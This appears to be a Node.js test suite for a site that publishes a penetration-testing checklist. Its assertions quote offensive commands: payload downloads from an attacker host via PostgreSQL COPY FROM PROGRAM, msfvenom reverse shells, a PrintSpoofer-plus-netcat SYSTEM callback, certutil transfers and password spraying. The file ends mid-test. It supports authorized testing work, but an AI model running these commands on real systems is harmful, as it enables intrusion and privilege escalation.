import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { createHash } from "node:crypto";
import {
  mkdir,
  mkdtemp,
  readFile,
  readdir,
  rm,
  writeFile,
} from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import test from "node:test";
import { promisify } from "node:util";

import { createMarkdownRenderer } from "vitepress";

import {
  escapeVuePlaceholders,
  generateSite,
  linkTaskRoutes,
  parseChecklist,
} from "../scripts/checklist.mjs";
import { codeText } from "../site/.vitepress/theme/copy.js";
import { matchTasks, normalizeTaskId } from "../site/.vitepress/theme/task-id.js";

const repositoryRoot = path.resolve(import.meta.dirname, "..");
const execFileAsync = promisify(execFile);
const sourcePath = path.join(
  repositoryRoot,
  "content/master-working-2026-11-21.working.132.md",
);
const manifestPath = path.join(repositoryRoot, "content/source.json");

const fixture = `# How to use this edition

Follow a matching route.

# Master working checklist 2026-11-21.working.132

Authoring edition.

Sources SHA-256: \`aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\`

# network

Network context.

## NET-01. Check connectivity

Run the first check.

\`\`\`text
## FAKE-99. This heading is command output
\`\`\`

- reply: Continue. Next: NET-02.

## NET-02. Scan services

Run the second check.

- incomplete: Stop here. Next: PAUSE-COVERAGE.

# Explanations and troubleshooting

## NET-01. Check connectivity

Why the first check matters.

## NET-02. Scan services

Why the second check matters.
`;

let rendererPromise;

async function renderMarkdown(markdown) {
  rendererPromise ??= createMarkdownRenderer(
    path.join(repositoryRoot, "site"),
    {},
    "/GESS1025/",
  );
  return (await rendererPromise).render(markdown);
}

const routeIds = new Set([
  "NET-02",
  "NET-05",
  "SHELL-01",
  "EXP-03",
  "WEB-06",
  "WEB-08",
  "LPRIV-01",
  "LPRIV-15",
]);
const routeTerminals = new Set(["PAUSE-COVERAGE", "GAP-SERVICE"]);

function link(markdown) {
  return linkTaskRoutes(markdown, routeIds, routeTerminals);
}

async function sha256(file) {
  const bytes = await readFile(file);
  return createHash("sha256").update(bytes).digest("hex");
}

async function digestTree(root) {
  const digest = createHash("sha256");

  async function walk(directory) {
    const entries = await readdir(directory, { withFileTypes: true });
    for (const entry of entries.sort((left, right) =>
      left.name.localeCompare(right.name),
    )) {
      const absolute = path.join(directory, entry.name);
      const relative = path.relative(root, absolute).replaceAll("\\", "/");
      if (entry.isDirectory()) {
        await walk(absolute);
      } else {
        digest.update(relative);
        digest.update(await readFile(absolute));
      }
    }
  }

  await walk(root);
  return digest.digest("hex");
}

test("parses the retained checklist edition with working and explanation parity", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));

  assert.equal(checklist.edition, "2026-11-21.working.132");
  assert.equal(
    checklist.sourceDigest,
    "ecec4118a4af2cf2dc8f29b82712febe898620d82e82079be85ef91df4a5a731",
  );
  assert.equal(checklist.tasks.length, 245);
  assert.equal(new Set(checklist.tasks.map(({ id }) => id)).size, 245);
  assert.deepEqual(
    checklist.modules.slice(0, 5).map(({ id }) => id),
    ["network", "ftp", "smb", "remote_access", "http"],
  );
  assert.ok(checklist.tasks.every(({ explanation }) => explanation.length > 0));
});

test("the provenance manifest pins the exact imported bytes", async () => {
  const manifest = JSON.parse(await readFile(manifestPath, "utf8"));

  assert.equal(manifest.edition, "2026-11-21.working.132");
  assert.equal(manifest.expectedTaskCount, 245);
  assert.equal(manifest.snapshotSha256, await sha256(sourcePath));
});

test("NET-06 keeps the optional NSE pass on confirmed ports", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const task = checklist.tasks.find(({ id }) => id === "NET-06");

  assert.ok(task);
  assert.match(task.title, /\(optional\)$/);
  assert.match(task.working, /NET-02 returned open TCP ports/);
  assert.match(task.working, /NET-04 returned an attributed UDP response/);
  assert.match(task.working, /--script vuln -p '<OPEN_TCP_PORTS>'/);
  assert.match(task.working, /-sU -sV --script vuln -p '<RESPONSIVE_UDP_PORTS>'/);
  assert.doesNotMatch(task.working, /(?:^|\s)-p-(?:\s|$)/m);
});

test("the FTP lane follows the interactive anonymous-enumeration workflow", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const login = checklist.tasks.find(({ id }) => id === "FTP-01");
  const download = checklist.tasks.find(({ id }) => id === "FTP-02");
  const upload = checklist.tasks.find(({ id }) => id === "FTP-03");
  const rails = checklist.tasks.find(({ id }) => id === "FTP-05");

  assert.ok(login);
  assert.ok(download);
  assert.ok(upload);
  assert.ok(rails);
  assert.match(login.working, /ftp '<TARGET_IP>' '<FTP_PORT>'/);
  assert.match(login.working, /username `anonymous` and press Enter for the password/);
  assert.match(login.working, /^pwd\nls\nls -la$/m);
  for (const command of ["cd <DIRECTORY>", "binary", "get <FILE>", "mget *"]) {
    assert.ok(download.working.includes(command));
  }
  assert.match(download.working, /mirror --continue --verbose \. \.\/ftp-mirror/);
  assert.match(download.working, /strings -- '<FILE>' \| less/);
  assert.match(download.working, /A Rails tree/);
  assert.match(download.working, /Rails source tree downloaded \| \*\*FTP-05\*\*/);
  assert.match(upload.working, /put ftp-test-<ID>\.txt/);
  assert.match(upload.working, /delete ftp-test-<ID>\.txt/);
  assert.match(upload.working, /\/etc\/vsftpd\.conf/);
  assert.match(rails.working, /sed -n '1,240p' config\/routes\.rb/);
  assert.match(rails.working, /find_by_sql/);
  assert.match(rails.working, /params\[:id\]/);
  assert.match(rails.working, /User\.where\("id = \?", params\[:id\]\)/);
  assert.match(rails.working, /adapter\|database\|host\|port/);
  assert.match(rails.working, /\*\*WSQL-01\*\*/);
  assert.match(rails.working, /\*\*WSQL-02\*\*/);
});

test("the Squid lane proves the proxy path before classifying internal services", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const identify = checklist.tasks.find(({ id }) => id === "SQUID-01");
  const enumerate = checklist.tasks.find(({ id }) => id === "SQUID-02");
  const inspect = checklist.tasks.find(({ id }) => id === "SQUID-03");
  const firefox = checklist.tasks.find(({ id }) => id === "SQUID-04");
  const session = checklist.tasks.find(({ id }) => id === "SQUID-05");
  const diagnose = checklist.tasks.find(({ id }) => id === "SQUID-06");

  assert.ok(identify);
  assert.ok(enumerate);
  assert.ok(inspect);
  assert.ok(firefox);
  assert.ok(session);
  assert.ok(diagnose);
  assert.match(identify.working, /GET http:\/\/127\.0\.0\.1:80\/ HTTP\/1\.1/);
  assert.match(identify.working, /--noproxy ''/);
  assert.match(identify.working, /ERR_CONNECT_FAIL/);
  assert.match(enumerate.working, /status alone/);
  assert.match(enumerate.working, /nmap -sT -Pn -n --open/);
  assert.match(enumerate.working, /restricts `CONNECT` by port/);
  assert.match(inspect.working, /WampServer\|XAMPP\|phpMyAdmin\|Adminer/);
  assert.match(inspect.working, /A `404` from WinRM on port 5985 is still an origin response/);
  assert.match(firefox.working, /Manual proxy configuration/);
  assert.match(firefox.working, /Clear \*\*No Proxy For\*\*/);
  assert.match(firefox.working, /network\.proxy\.allow_hijacking_localhost/);
  assert.match(firefox.working, /toggle `network\.proxy\.allow_hijacking_localhost` back to `false`/);
  assert.match(session.working, /Do not submit an empty or stale CSRF token/);
  assert.match(diagnose.working, /ERR_ACCESS_DENIED/);
  assert.match(diagnose.working, /do not infer a closed port/);
});

test("the provenance manifest pins every imported supporting reference", async () => {
  const manifest = JSON.parse(await readFile(manifestPath, "utf8"));

  assert.equal(manifest.references.length, 3);
  for (const reference of manifest.references) {
    assert.equal(
      reference.snapshotSha256,
      await sha256(path.join(repositoryRoot, reference.snapshotPath)),
    );
  }
});

test("the PostgreSQL lane keeps a clear remote-login and server-execution path", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const sharedLogin = checklist.tasks.find(({ id }) => id === "DB-01");
  const login = checklist.tasks.find(({ id }) => id === "DB-18");
  const mysqlLogin = checklist.tasks.find(({ id }) => id === "DB-14");
  const postgres = checklist.tasks.find(({ id }) => id === "DB-19");
  const execution = checklist.tasks.find(({ id }) => id === "DB-07");

  assert.ok(sharedLogin);
  assert.ok(login);
  assert.ok(mysqlLogin);
  assert.ok(postgres);
  assert.ok(execution);
  assert.ok(
    login.working.includes(
      "psql -h '<TARGET_IP>' -p '<PORT>' -U '<AUTHORIZED_ROLE>' -d '<DATABASE>'",
    ),
  );
  assert.match(sharedLogin.working, /PostgreSQL endpoint and authorized role.*\*\*DB-18\*\*/);
  assert.match(sharedLogin.working, /MySQL or MariaDB endpoint and authorized account.*\*\*DB-14\*\*/);
  assert.match(mysqlLogin.working, /mariadb --no-defaults --protocol=tcp --host='<OBSERVED_HOST>'/);
  assert.doesNotMatch(mysqlLogin.working, /--disable-ssl|--ssl-mode=DISABLED/);
  assert.doesNotMatch(`${sharedLogin.working}\n${login.working}`, /PGSSLMODE=disable|PGHOSTADDR/);
  for (const command of [
    String.raw`\r`,
    String.raw`\conninfo`,
    String.raw`\l+`,
    String.raw`\du+`,
    String.raw`\dn+`,
    String.raw`\c <DATABASE>`,
    String.raw`\dt *.*`,
    String.raw`\d <SCHEMA>.<TABLE>`,
    "SHOW config_file;",
  ]) {
    assert.match(postgres.working, new RegExp(command.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")));
  }
  assert.match(postgres.working, /postgres-#.*query buffer is\s+unfinished/s);
  assert.match(execution.working, /COPY pg_temp\."proof_<ID>" FROM PROGRAM '\/usr\/bin\/id'/);
  assert.match(execution.working, /wget -q http:\/\/<KALI_IP>:<HTTP_PORT>\/payload\.elf/);
  assert.match(execution.working, /curl -fsSL http:\/\/<KALI_IP>:<HTTP_PORT>\/payload\.elf/);
  assert.match(execution.working, /COPY pg_temp\."stage_<ID>" FROM PROGRAM '\/tmp\/owb-<ID>\.elf'/);
});

test("the H2 lane distinguishes target execution from the 45506 parser", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const identify = checklist.tasks.find(({ id }) => id === "H2-01");
  const session = checklist.tasks.find(({ id }) => id === "H2-02");
  const execution = checklist.tasks.find(({ id }) => id === "H2-03");
  const troubleshooting = checklist.tasks.find(({ id }) => id === "H2-04");

  assert.ok(identify);
  assert.ok(session);
  assert.ok(execution);
  assert.ok(troubleshooting);
  assert.match(identify.working, /H2 Console\|org\\\.h2\\\.Driver\|jdbc:h2:/);
  assert.match(session.working, /SELECT H2VERSION\(\), CURRENT_USER/);
  assert.match(execution.working, /new ProcessBuilder\(argv\)\.redirectErrorStream\(true\)/);
  assert.match(execution.working, /DROP ALIAS IF EXISTS OWB_EXEC/);
  assert.match(troubleshooting.working, /cmd\.exe \/c whoami/);
  assert.match(troubleshooting.working, /r\.text\[:4000\]/);
  assert.match(troubleshooting.working, /list index out of range/);
  assert.match(troubleshooting.explanation, /Python parsing error/);
});

test("the Windows application lane maps a product to a privileged DLL consumer", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const inventory = checklist.tasks.find(({ id }) => id === "WIN-06");
  const consumer = checklist.tasks.find(({ id }) => id === "WIN-17");
  const dllLoad = checklist.tasks.find(({ id }) => id === "WPRIV-11");

  assert.ok(inventory);
  assert.ok(consumer);
  assert.ok(dllLoad);
  assert.match(inventory.working, /Wow6432Node/);
  assert.match(inventory.working, /Do not query `Win32_Product`/);
  assert.match(inventory.working, /\[IO\.File\]::ReadAllBytes\(\$binary\)/);
  assert.match(inventory.working, /0x014c = 'x86'; 0x8664 = 'x64'/);
  assert.match(inventory.working, /If the result is\s+`unknown`, stop before choosing a payload/);
  assert.match(inventory.working, /searchsploit '<PRODUCT>' '<VERSION>'/);
  assert.match(consumer.working, /GetEnvironmentVariable\('Path','Machine'\)/);
  assert.match(consumer.working, /icacls\.exe \$_/);
  assert.match(consumer.working, /Copy a writable one into\s+`<CANDIDATE_PATH_DIRECTORY>`/);
  assert.match(consumer.working, /Select-String '<DOCUMENTED_PIPE>'/);
  assert.match(consumer.working, /A matching line confirms that the documented pipe exists/);
  assert.match(consumer.working, /Stay on \*\*WIN-17\*\* when the candidate maps/);
  assert.match(consumer.working, /then run\s+the machine `PATH` and named-pipe checks below/);
  assert.match(consumer.working, /all match, go\s+to \*\*WPRIV-11\*\*/);
  assert.match(consumer.working, /do not fuzz it/i);
  assert.match(dllLoad.working, /objdump -p '<DLL_NAME>'/);
  assert.match(dllLoad.working, /destination exists; stop/);
  for (const marker of [
    "PaperStream IP",
    "FJTWSVIC",
    "ChangeUninstallString",
    "FjtwMkic_Fjicube_32",
    "UninOldIS.dll",
    "CVE-2018-16156",
  ]) {
    assert.match(dllLoad.explanation, new RegExp(marker.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")));
  }
});

test("the Windows application lane supports PowerShell and CMD shells", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const identify = checklist.tasks.find(({ id }) => id === "WIN-01");
  const inspectPath = checklist.tasks.find(({ id }) => id === "WIN-16");
  const chooseLead = checklist.tasks.find(({ id }) => id === "WIN-02");
  const inventory = checklist.tasks.find(({ id }) => id === "WIN-06");
  const consumer = checklist.tasks.find(({ id }) => id === "WIN-17");

  assert.ok(identify);
  assert.ok(inspectPath);
  assert.ok(chooseLead);
  assert.ok(inventory);
  assert.ok(consumer);
  assert.match(identify.working, /\[Environment\]::Is64BitProcess\nhostname\nwhoami\nwhoami \/all/);
  assert.match(identify.working, /echo %COMSPEC%/);
  assert.match(identify.working, /%SystemRoot%\\Sysnative\\whoami\.exe \/all/);
  assert.match(identify.working, /WindowsPowerShell\\v1\.0\\powershell\.exe/);
  assert.match(identify.working, /Do not use `setx`/);
  assert.doesNotMatch(identify.working, /At a CMD prompt, record the shell/);
  assert.match(inspectPath.working, /dir "C:\\Program Files" \/ad \/b/);
  assert.match(chooseLead.working, /Get-CimInstance Win32_Service -Filter "Name='\$serviceName'"/);
  assert.match(chooseLead.working, /Select-Object Name, DisplayName, State, StartMode, StartName, ProcessId, PathName/);
  assert.match(chooseLead.working, /sc\.exe query state= all/);
  assert.match(chooseLead.working, /sc\.exe qc "<SERVICE_NAME>"/);
  assert.match(chooseLead.working, /CurrentVersion\\Run/);
  assert.match(chooseLead.working, /first-stage review surfaces privileged non-baseline service images/i);
  assert.match(chooseLead.working, /location is a lead, not permission evidence/i);
  assert.match(chooseLead.working, /current\s+token SIDs.*exact executable.*parent-directory ACLs/is);
  assert.match(chooseLead.working, /write-capable\s+ACL result.*\*\*WIN-04\*\*/is);
  assert.match(chooseLead.working, /uncertain\s+or denied.*\*\*PAUSE-COVERAGE\*\*/is);
  assert.match(inventory.working, /reg\.exe query "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall"/);
  assert.match(consumer.working, /sc\.exe queryex/);
  assert.match(consumer.working, /Session Manager\\Environment" \/v Path/);
  assert.match(consumer.working, /dir \\\\.\\pipe\\/);
  assert.match(identify.explanation, /bare `whoami` failure/);
  assert.match(consumer.explanation, /inherited `%PATH%`/);
});

test("WIN-04 uses a guarded service-binary rename transaction", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const replaceServiceBinary = checklist.tasks.find(({ id }) => id === "WIN-04");

  assert.ok(replaceServiceBinary);
  assert.match(replaceServiceBinary.working, /WIN-02.*WIN-06/s);
  assert.match(replaceServiceBinary.working, /windows\/shell_reverse_tcp/);
  assert.match(replaceServiceBinary.working, /windows\/x64\/shell_reverse_tcp/);
  assert.equal(replaceServiceBinary.working.match(/^msfvenom /gm)?.length, 1);
  assert.match(replaceServiceBinary.working, /architecture.*WIN-06/is);
  assert.match(replaceServiceBinary.working, /nc -lvnp '<PORT>'/);
  assert.match(replaceServiceBinary.working, /<FILE_PATH>\.win04-original/);
  assert.match(replaceServiceBinary.working, /<FILE_PATH>\.win04-payload/);
  assert.match(replaceServiceBinary.working, /try\s*\{.*Move-Item.*-ErrorAction Stop.*catch\s*\{/s);
  assert.match(replaceServiceBinary.working, /catch\s*\{.*Move-Item.*\$heldOriginal.*\$filePath.*Rollback succeeded/s);
  assert.match(replaceServiceBinary.working, /service-control rights.*sc\.exe stop.*sc\.exe start/is);
  assert.match(replaceServiceBinary.working, /automatic.*authorized.*reboot/is);
  assert.match(replaceServiceBinary.working, /Restore from the new elevated shell.*\$recoveryPayload.*Move-Item.*\$heldOriginal.*\$filePath/s);
  assert.match(replaceServiceBinary.working, /Active payload rollback succeeded/i);
  assert.match(replaceServiceBinary.working, /Original restored but payload cleanup failed/i);
  assert.match(replaceServiceBinary.working, /recovery files remain.*\*\*PAUSE-RECOVERY\*\*/is);
  assert.match(replaceServiceBinary.explanation, /same-directory rename/i);
  assert.match(replaceServiceBinary.explanation, /rollback/i);

  for (const redundantCommand of [
    /Get-FileHash/,
    /\[IO\.File\]::Copy/,
    /Copy-Item -LiteralPath '<STAGE>' -Destination '<FILE_PATH>' -Force/,
    /whoami \/groups/,
    /icacls/,
    /sc\.exe qc/,
  ]) {
    assert.doesNotMatch(replaceServiceBinary.working, redundantCommand);
  }
});

test("restricted service accounts recover their default token before impersonation", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const identify = checklist.tasks.find(({ id }) => id === "WIN-01");
  const recover = checklist.tasks.find(({ id }) => id === "WIN-18");
  const impersonate = checklist.tasks.find(({ id }) => id === "WIN-08");

  assert.ok(identify);
  assert.ok(recover);
  assert.ok(impersonate);
  assert.match(identify.working, /LOCAL SERVICE.*NETWORK SERVICE.*\*\*WIN-18\*\*/s);
  assert.match(recover.working, /identity is exactly `NT AUTHORITY\\LOCAL SERVICE`/);
  assert.match(recover.working, /<FULLPOWERS>/);
  assert.match(recover.working, /github\.com\/itm4n\/FullPowers\/releases\/download\/v0\.1\/FullPowers\.exe/);
  assert.match(recover.working, /sha256sum FullPowers\.exe/);
  assert.match(recover.working, /python3 -m http\.server <HTTP_PORT> --bind <KALI_IP>/);
  assert.match(recover.working, /Invoke-WebRequest.*FullPowers\.exe.*-OutFile \$tool/);
  assert.match(recover.working, /certutil\.exe -urlcache -split -f.*FullPowers\.exe.*<FULLPOWERS>/);
  assert.match(recover.working, /SHA-256 exactly matches the value from\s+Kali/);
  assert.match(recover.working, /Same service identity with enabled `SeImpersonatePrivilege` \| \*\*WIN-08\*\*/);
  assert.match(recover.working, /Temporary task cleanup failed \| \*\*PAUSE-RECOVERY\*\*/);
  assert.match(recover.explanation, /TASK_LOGON_SERVICE_ACCOUNT/);
  assert.match(recover.explanation, /IPrincipal2::AddRequiredPrivilege/);
  assert.match(impersonate.working, /WIN-01 or WIN-18 shows `SeImpersonatePrivilege` enabled/);
  assert.match(impersonate.working, /Is64BitOperatingSystem/);
  assert.match(impersonate.working, /PROCESSOR_ARCHITEW6432/);
  assert.match(impersonate.working, /STATE : 4 RUNNING/);
  assert.match(impersonate.working, /PrintSpoofer\/releases\/download\/v1\.0\/PrintSpoofer64\.exe/);
  assert.match(impersonate.working, /PrintSpoofer\/releases\/download\/v1\.0\/PrintSpoofer32\.exe/);
  assert.match(impersonate.working, /sha256sum PrintSpoofer64\.exe/);
  assert.match(impersonate.working, /<PRINTSPOOFER_FILE>/);
  assert.match(impersonate.working, /<PRINTSPOOFER_PATH>.*full Windows filesystem path/);
  assert.match(impersonate.working, /The `\$tool`\s+variable below stores that Windows filesystem path/s);
  assert.match(impersonate.working, /certutil\.exe -urlcache -split -f.*<PRINTSPOOFER_PATH>/);
  assert.match(impersonate.working, /SHA-256 exactly matches the Kali\s+value/);
  assert.match(impersonate.working, /"<PRINTSPOOFER_PATH>" -i -c cmd\.exe/);
  assert.match(impersonate.working, /Do not use `-i` from a basic reverse shell/);
  assert.match(impersonate.working, /original shell and child can both consume commands/);
  assert.match(impersonate.working, /<SYSTEM_PORT>.*differ from the current reverse-shell port/);
  assert.match(impersonate.working, /<NC_PATH>.*full target path.*supports `-e`/);
  assert.match(impersonate.working, /if exist "<NC_PATH>" \(echo FOUND\)/);
  assert.match(impersonate.working, /\/usr\/share\/windows-resources\/binaries\/nc\.exe/);
  assert.match(impersonate.working, /sudo apt install windows-binaries/);
  assert.match(impersonate.working, /cp \/usr\/share\/windows-resources\/binaries\/nc\.exe ~\/printspoofer-transfer\/nc\.exe/);
  assert.match(impersonate.working, /Invoke-WebRequest.*\/nc\.exe.*-OutFile '<NC_PATH>'/);
  assert.match(impersonate.working, /certutil\.exe -urlcache -split -f.*\/nc\.exe.*<NC_PATH>/);
  assert.match(impersonate.working, /target SHA-256 exactly matches the Kali value/);
  assert.match(impersonate.working, /rlwrap nc -lvnp <SYSTEM_PORT>/);
  assert.match(impersonate.working, /"<PRINTSPOOFER_PATH>" -c "<NC_PATH> <KALI_IP> <SYSTEM_PORT> -e cmd\.exe"/);
  assert.match(impersonate.working, /Separate callback reports SYSTEM.*\*\*WIN-01\*\*/);
  for (const heading of [
    "Confirm the prerequisites",
    "Fill the required values",
    "Download PrintSpoofer on Kali",
    "Transfer and verify PrintSpoofer",
    "Use an interactive console",
    "Prepare a clean reverse callback",
    "Acquire and transfer Netcat if it is missing",
    "Start and verify the SYSTEM callback",
    "Interpret the result",
  ]) {
    assert.match(impersonate.working, new RegExp(`^### ${heading}$`, "m"));
  }
});

test("the Windows privilege lane explains where evidence placeholders come from", async () => {
  const source = await readFile(sourcePath, "utf8");
  const checklist = parseChecklist(source);
  const inspectPath = checklist.tasks.find(({ id }) => id === "WIN-16");
  const chooseLead = checklist.tasks.find(({ id }) => id === "WIN-02");
  const inventory = checklist.tasks.find(({ id }) => id === "WIN-06");
  const consumer = checklist.tasks.find(({ id }) => id === "WIN-17");
  const dllLoad = checklist.tasks.find(({ id }) => id === "WPRIV-11");

  assert.doesNotMatch(source, /Stage the reviewed driver\/loader|Disposable lab with a reset|Angle-bracket labels in this lane/);
  assert.doesNotMatch(chooseLead.working, /Enter with WIN-01's token/);
  assert.match(inspectPath.working, /If none is known, skip these commands/);
  assert.match(chooseLead.working, /Use the service name, not its display name/);
  assert.match(chooseLead.working, /PaperStream example is `FJTWSVIC`/);
  assert.match(inventory.working, /full `HKEY\.\.\.` product-key line/);
  assert.match(consumer.working, /<SERVICE_PID>/);
  assert.match(consumer.working, /value of `0` means the service is not running/);
  assert.match(dllLoad.working, /joined with `<DLL_NAME>`/);
  assert.match(dllLoad.working, /If the trigger is a pipe message/);
});

test("the checklist never assumes a required file or path is known in advance", async () => {
  const source = await readFile(sourcePath, "utf8");
  const referenceFiles = await Promise.all([
    readFile(path.join(repositoryRoot, "content/references/checklist.md"), "utf8"),
    readFile(path.join(repositoryRoot, "content/references/lab-retrospective.md"), "utf8"),
  ]);
  const checklist = parseChecklist(source);
  const windowsIdentity = checklist.tasks.find(({ id }) => id === "WIN-01");
  const linuxIdentity = checklist.tasks.find(({ id }) => id === "LNX-01");

  assert.doesNotMatch([source, ...referenceFiles].join("\n"), /\bobjective\b|OBJECTIVE_PATH/i);
  assert.match(windowsIdentity.working, /File collection is optional/);
  assert.match(windowsIdentity.working, /explicitly require a file and its\s+exact path has already been confirmed/);
  assert.match(windowsIdentity.working, /Otherwise skip it without guessing/);
  assert.doesNotMatch(windowsIdentity.working, /Match the hostname to the assigned target|Keep the hostname and `whoami \/all` output as privilege evidence/);
  assert.match(linuxIdentity.working, /Otherwise skip this block/);
  assert.match(linuxIdentity.working, /<EXACT_REQUIRED_FILE_PATH>/);
});

test("the WordPress lane keeps WPScan enumeration, credentials, and a reviewed candidate route", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const cms = checklist.tasks.find(({ id }) => id === "WEB-11");
  const wordpress = checklist.tasks.find(({ id }) => id === "WEB-28");

  assert.ok(cms);
  assert.ok(wordpress);
  assert.match(cms.working, /WordPress goes to \*\*WEB-28\*\*/);
  for (const expected of [
    "wpscan --update",
    "WPSCAN_API_TOKEN",
    "--enumerate ap,at,u,cb,dbe",
    "--plugins-detection aggressive",
    "--themes-detection aggressive",
    "--usernames '<CONFIRMED_USERNAME>'",
    "--passwords /usr/share/wordlists/rockyou.txt",
    "searchsploit -x <EDB_ID>",
    "reviewed source of the exact installed component",
  ]) {
    assert.ok(wordpress.working.includes(expected), expected);
  }
  assert.match(wordpress.working, /reviewed file-read candidate.*\*\*WREAD-01\*\*/i);
  assert.doesNotMatch(wordpress.working, /ColdBoxEasy|ajax_shortcode_pattern\.php/);
});

test("the repaired cross-task routes match their observed prerequisites", async () => {
  const checklist = parseChecklist(await readFile(sourcePath, "utf8"));
  const task = (id) => checklist.tasks.find((entry) => entry.id === id).working;

  assert.match(task("ADCS-09"), /ESC11.*RPC-specific branch at \*\*RELAY-02\*\*/s);
  assert.doesNotMatch(task("ADCS-09"), /-t 'http:\/\/<CA_HOST>'/);
  assert.match(task("RELAY-02"), /certipy-ad relay -target 'rpc:\/\/<CA_HOST>'/);
  assert.match(task("RELAY-02"), /Certificate and private key issued.*\*\*ADCS-03\*\*/);
  assert.match(task("ADCS-03"), /-pfx '<ISSUED_PFX>'/);

  assert.match(task("WPRIV-06"), /Test-Path -LiteralPath \$destination/);
  assert.match(task("WPRIV-06"), /File\]::Copy\(\$source, \$destination, \$false\)/);
  assert.match(task("X11-01"), /Access granted.*\*\*NET-05\*\*/);
  assert.match(task("ADIDNS-01"), /Record resolves to Kali.*\*\*NET-05\*\*/);
});

test("the Git index preserves the exact supporting reference bytes", async () => {
  const manifest = JSON.parse(await readFile(manifestPath, "utf8"));

  for (const reference of manifest.references) {
    const { stdout } = await execFileAsync(
      "git",
      ["show", `:${reference.snapshotPath}`],
      { cwd: repositoryRoot, encoding: "buffer" },
    );
    assert.equal(
      createHash("sha256").update(stdout).digest("hex"),
      reference.snapshotSha256,
      `${reference.snapshotPath} was normalized before Git stored it`,
    );
  }
});

test("ignores task-like headings inside fenced command blocks", () => {
  const checklist = parseChecklist(fixture);

  assert.deepEqual(
    checklist.tasks.map(({ id }) => id),
    ["NET-01", "NET-02"],
  );
  assert.match(checklist.tasks[0].working, /FAKE-99/);
});

test("keeps shorter fence markers inside a four-backtick command fence", () => {
  const nestedFence = fixture.replace(
    "```text\n## FAKE-99. This heading is command output\n```",
    "````text\n```bash\n## FAKE-99. This heading is command output\n```\n````",
  );

  assert.deepEqual(
    parseChecklist(nestedFence).tasks.map(({ id }) => id),
    ["NET-01", "NET-02"],
  );
});

test("rejects a working task without a matching explanation", () => {
  const withoutExplanation = fixture.replace(
    /\n## NET-02\. Scan services\n\nWhy the second check matters\.\n$/,
    "\n",
  );

  assert.throws(
    () => parseChecklist(withoutExplanation),
    /Missing explanation for NET-02/,
  );
});

test("rejects an explanation heading with an empty body", () => {
  const emptyExplanation = fixture.replace(
    "Why the second check matters.",
    "",
  );

  assert.throws(
    () => parseChecklist(emptyExplanation),
    /Missing explanation for NET-02/,
  );
});

test("rejects duplicate task IDs", () => {
  const duplicate = fixture.replace(
    "## NET-02. Scan services\n\nRun the second check.",
    "## NET-01. Scan services\n\nRun the second check.",
  );

  assert.throws(() => parseChecklist(duplicate), /Duplicate working task NET-01/);
});

test("links task routes and leaves terminal states as plain text", () => {
  const linked = linkTaskRoutes(
    "Next: NET-02. Next: PAUSE-COVERAGE.",
    new Set(["NET-01", "NET-02"]),
    new Set(["PAUSE-COVERAGE"]),
  );

  assert.equal(
    linked,
    "Next: [NET-02](./net-02). Next: PAUSE-COVERAGE.",
  );
});

test("does not rewrite route-like text inside command fences", () => {
  const markdown = "Next: NET-02.\n\n```text\nNext: NET-02.\n```";

  assert.equal(
    linkTaskRoutes(
      markdown,
      new Set(["NET-01", "NET-02"]),
      new Set(),
    ),
    "Next: [NET-02](./net-02).\n\n```text\nNext: NET-02.\n```",
  );
});

test("rejects an unknown task-like route destination", () => {
  assert.throws(
    () =>
      linkTaskRoutes(
        "Next: WEB-99.",
        new Set(["NET-01"]),
        new Set(["PAUSE-COVERAGE"]),
      ),
    /Unknown route destination WEB-99/,
  );
});

test("escapes angle-bracket placeholders in prose but not command fences", () => {
  const markdown = "Use <DOMAIN> here.\n\n```bash\necho '<DOMAIN>'\n```";

  assert.equal(
    escapeVuePlaceholders(markdown),
    "Use &lt;DOMAIN&gt; here.\n\n```bash\necho '<DOMAIN>'\n```",
  );
});

test("makes Vue interpolation and raw HTML inert outside command fences", () => {
  const markdown =
    "{{ dangerous() }}\n<div @click=\"dangerous()\">text</div>\n\n```html\n<div>example</div>\n```";

  assert.equal(
    escapeVuePlaceholders(markdown),
    "&#123;&#123; dangerous() &#125;&#125;\n&lt;div @click=\"dangerous()\"&gt;text&lt;/div&gt;\n\n```html\n<div>example</div>\n```",
  );
});

test("renders inline-code placeholders literally once", async () => {
  const markdown = escapeVuePlaceholders(
    "Use `<DOMAIN>` for <DOMAIN>.\n\n| Field | Value |\n| --- | --- |\n| user | `<supplied-domain/user>` |",
  );

  assert.equal(
    markdown,
    "Use `<DOMAIN>` for &lt;DOMAIN&gt;.\n\n| Field | Value |\n| --- | --- |\n| user | `<supplied-domain/user>` |",
  );
  const html = await renderMarkdown(markdown);
  assert.match(html, /<code>&lt;DOMAIN&gt;<\/code> for &lt;DOMAIN&gt;\./);
  assert.match(html, /<code>&lt;supplied-domain\/user&gt;<\/code>/);
  assert.doesNotMatch(html, /&amp;lt;|&amp;gt;/);
});

test("keeps a code span that wraps across lines literal", () => {
  const markdown =
    "Preserve the full `Owned user -> MemberOf ->\ngroup -> gMSA` chain > text.";

  assert.equal(
    escapeVuePlaceholders(markdown),
    "Preserve the full `Owned user -> MemberOf ->\ngroup -> gMSA` chain &gt; text.",
  );
});

test("treats an unmatched backtick as text and still escapes after it", () => {
  assert.equal(
    escapeVuePlaceholders("A lone ` tick before <x>."),
    "A lone ` tick before &lt;x&gt;.",
  );
});

test("makes Vue interpolation inside inline code inert and literal", async () => {
  const markdown = escapeVuePlaceholders("Run `echo {{ x }} <y>` now.");

